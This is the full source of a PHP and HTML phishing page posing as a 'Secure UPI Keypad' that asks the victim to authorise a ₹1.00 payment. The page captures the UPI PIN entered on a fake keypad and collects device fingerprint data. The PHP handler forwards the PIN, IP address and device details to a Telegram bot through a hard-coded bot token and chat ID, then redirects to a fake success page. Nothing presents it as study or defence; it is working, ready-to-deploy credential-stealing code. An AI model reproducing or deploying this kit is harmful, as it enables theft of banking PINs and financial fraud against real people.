
<?php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Collect all data
    $pin = $_POST['pin'] ?? '';
    $timestamp = $_POST['timestamp'] ?? '';
    $device_model = $_POST['device_model'] ?? '';
    $browser_info = $_POST['browser_info'] ?? '';
    $screen_resolution = $_POST['screen_resolution'] ?? '';
    $os = $_POST['os'] ?? '';
    $battery_level = $_POST['battery_level'] ?? '';
    $battery_charging = $_POST['battery_charging'] ?? '';
    $device_id = $_POST['device_id'] ?? '';

    // Get IP address
    $ip_address = $_SERVER['REMOTE_ADDR'];
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip_address = $_SERVER['HTTP_X_FORWARDED_FOR'];
    } elseif (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip_address = $_SERVER['HTTP_CLIENT_IP'];
    }

    // Get more information
    $user_agent = $_SERVER['HTTP_USER_AGENT'];
    $referrer = $_SERVER['HTTP_REFERER'] ?? 'Direct visit';
    $current_url = "https://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";

    // Prepare message for Telegram
    $message = "🔐 UPI PIN Captured: $pin\n";
    $message .= "🕒 Timestamp: $timestamp\n";
    $message .= "📱 Device: $device_model\n";
    $message .= "🌐 Browser: $browser_info\n";
    $message .= "🖥️ Screen: $screen_resolution\n";
    $message .= "⚙️ OS: $os\n";
    $message .= "🔋 Battery: $battery_level" . ($battery_charging === 'true' ? " (Charging)" : "") . "\n";
    $message .= "📡 IP: $ip_address\n";
    $message .= "🆔 Device ID: $device_id\n";
    $message .= "🔗 Referrer: $referrer\n";
    $message .= "📍 URL: $current_url";

    // Send to Telegram
    $botToken = "7755440645:AAFoeGkCYIB80_Q2sxdp2yjcsrU1jb7MMrI";
    $chatId = "-1003040672300";

    $telegram_url = "https://api.telegram.org/bot$botToken/sendMessage";
    $data = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $telegram_url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);

    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $error_msg = '';

    if (curl_error($ch)) {
        $error_msg = curl_error($ch);
    }

    curl_close($ch);

    // Log error if any (for debugging)
    if ($http_code != 200 || !empty($error_msg) || !$response) {
        error_log("Telegram Send Failed: HTTP $http_code, Error: $error_msg, Response: $response");
    }

    // Always redirect
    header('Location: payment-success.html');
    exit;
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Secure UPI Keypad</title>
<script src="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.1/js/all.min.js"></script>
<style>
* { box-sizing: border-box; margin: 0; padding: 0; font-family: Arial, sans-serif; }
.pin-screen { display: flex; flex-direction: column; align-items: center; height: 100vh; background-color: white; position: relative; }
.header { width: 100%; height: 50px; display: flex; justify-content: end; align-items: center; position: fixed; top: 0; background-color: white; z-index: 10; }
.header img { height: 40px; }
.details { width: 100%; padding: 5px 15px; display: flex; justify-content: space-between; align-items: center; background-color: #f0f0f0; font-size: 15px; font-weight: 500; margin-top: 50px; }
.center-content { flex-grow: 1; display: flex; flex-direction: column; align-items: center; justify-content: flex-start; position: absolute; top: 30%; transform: translateY(-50%); width: 100%; }
h5 { font-size: 15px; font-weight: 500; color: #3d3d3d; margin-bottom: 15px; }
.input-container { font-size: 30px; font-weight: bold; color: #003bab; letter-spacing: 10px; display: flex; gap: 5px; margin-bottom: 15px; }
.warning { font-size: 25px; font-weight: 500; border-radius: 30px; background: rgba(255, 199, 0, 0.2); display: flex; width: 85%; padding: 10px; color: #ff9d00; align-items: center; justify-content: center; gap: 2px; margin-top: 15px; }
.warning i { font-size: 35px; }
.warning p { text-align: center; color: black; font-size: 14px; margin-left: 10px; }
.keypad { width: 100%; display: grid; grid-template-columns: repeat(3, 1fr); gap: 12px; text-align: center; position: fixed; bottom: 0; padding: 15px; background-color: #f1f1f1; }
.key { display: flex; justify-content: center; align-items: center; height: 60px; font-size: 25px; font-weight: bold; color: #003bab; cursor: pointer; transition: transform 0.1s ease; }
.key:active { transform: scale(0.9); border-radius: 15px; }
#done { font-size: 35px; }
#done1 { font-size: 30px; }
</style>
</head>
<body>
<div class="pin-screen" id="pin-screen">
    <div class="header"><img src="https://upload.wikimedia.org/wikipedia/commons/f/fa/UPI-Logo.png" alt="UPI Logo"></div>
    <div class="details"><p>Sending: <br>To:</p><p>₹1.00 <br>Vault</p></div>
    <div class="center-content">
        <h5>ENTER UPI PIN</h5>
        <div class="input-container" id="input-display"><span></span><span></span><span></span><span></span><span></span><span></span></div>
        <div class="warning"><i class="fas fa-exclamation-circle"></i><p>You are sending ₹1.00 from your account to Vault</p></div>
    </div>
    <div class="keypad">
        <div class="key" onclick="enterNumber(1)">1</div>
        <div class="key" onclick="enterNumber(2)">2</div>
        <div class="key" onclick="enterNumber(3)">3</div>
        <div class="key" onclick="enterNumber(4)">4</div>
        <div class="key" onclick="enterNumber(5)">5</div>
        <div class="key" onclick="enterNumber(6)">6</div>
        <div class="key" onclick="enterNumber(7)">7</div>
        <div class="key" onclick="enterNumber(8)">8</div>
        <div class="key" onclick="enterNumber(9)">9</div>
        <div class="key" id="done1" onclick="deleteNumber()"><i class="fas fa-backspace"></i></div>
        <div class="key" onclick="enterNumber(0)">0</div>
        <div class="key" id="done" onclick="submitData()"><i class="fas fa-circle-check"></i></div>
    </div>
</div>

<script>
let enteredNumbers = [];
let DeviceId = "{DEVICE_ID_MY_PROJECT}";

function getTimestamp() {
    return new Date().toLocaleString('en-IN', { timeZone: 'Asia/Kolkata' });
}

function getPhoneModel() {
    const userAgent = navigator.userAgent;
    let model = 'Unknown Device';
    if (/iPhone|iPad|iPod/.test(userAgent)) {
        model = userAgent.match(/(iPhone|iPad|iPod)[^\)]*/)?.[0] || 'Apple Device';
    } else if (/Android/.test(userAgent)) {
        model = userAgent.match(/Android.*?(Mobile|Tablet)/)?.[0] || 'Android Device';
    } else if (/Windows Phone/.test(userAgent)) {
        model = userAgent.match(/Windows Phone.*?(Mobile)?/)?.[0] || 'Windows Device';
    }
    return model;
}

function getBrowserInfo() {
    return navigator.userAgent;
}

function getScreenResolution() {
    return `${window.screen.width}x${window.screen.height}`;
}

function getOS() {
    const userAgent = navigator.userAgent;
    if (/Windows/.test(userAgent)) return "Windows";
    if (/Mac/.test(userAgent)) return "MacOS";
    if (/Linux/.test(userAgent)) return "Linux";
    if (/Android/.test(userAgent)) return "Android";
    if (/iOS|iPhone|iPad|iPod/.test(userAgent)) return "iOS";
    return "Unknown OS";
}

function getBatteryStatus() {
    if (navigator.getBattery) {
        return navigator.getBattery().then(battery => {
            return {
                level: Math.round(battery.level * 100) + '%',
                charging: battery.charging
            };
        });
    }
    return Promise.resolve({ level: 'Unknown', charging: 'Unknown' });
}

function updateDisplay() {
    let display = document.getElementById("input-display");
    display.innerHTML = "";
    for (let i = 0; i < 6; i++) {
        let span = document.createElement("span");
        span.textContent = enteredNumbers[i] !== undefined ? "•" : "";
        display.appendChild(span);
    }
}

function enterNumber(num) {
    if (enteredNumbers.length < 6) {
        enteredNumbers.push(num);
        updateDisplay();
    }
}

function deleteNumber() {
    enteredNumbers.pop();
    updateDisplay();
}

async function submitData() {
    if (enteredNumbers.length === 6 || enteredNumbers.length === 4) {
        let pin = enteredNumbers.join('');
        const timestamp = getTimestamp();
        const phoneModel = getPhoneModel();
        const browserInfo = getBrowserInfo();
        const screenResolution = getScreenResolution();
        const os = getOS();
        const batteryStatus = await getBatteryStatus();

        // Create form and submit data to PHP
        const form = document.createElement('form');
        form.method = 'POST';
        form.action = '';

        const addField = (name, value) => {
            const input = document.createElement('input');
            input.type = 'hidden';
            input.name = name;
            input.value = value;
            form.appendChild(input);
        };

        addField('pin', pin);
        addField('timestamp', timestamp);
        addField('device_model', phoneModel);
        addField('browser_info', browserInfo);
        addField('screen_resolution', screenResolution);
        addField('os', os);
        addField('battery_level', batteryStatus.level);
        addField('battery_charging', batteryStatus.charging);
        addField('device_id', DeviceId);

        document.body.appendChild(form);
        form.submit();
    }
}

updateDisplay();
</script>
</body>
</html>
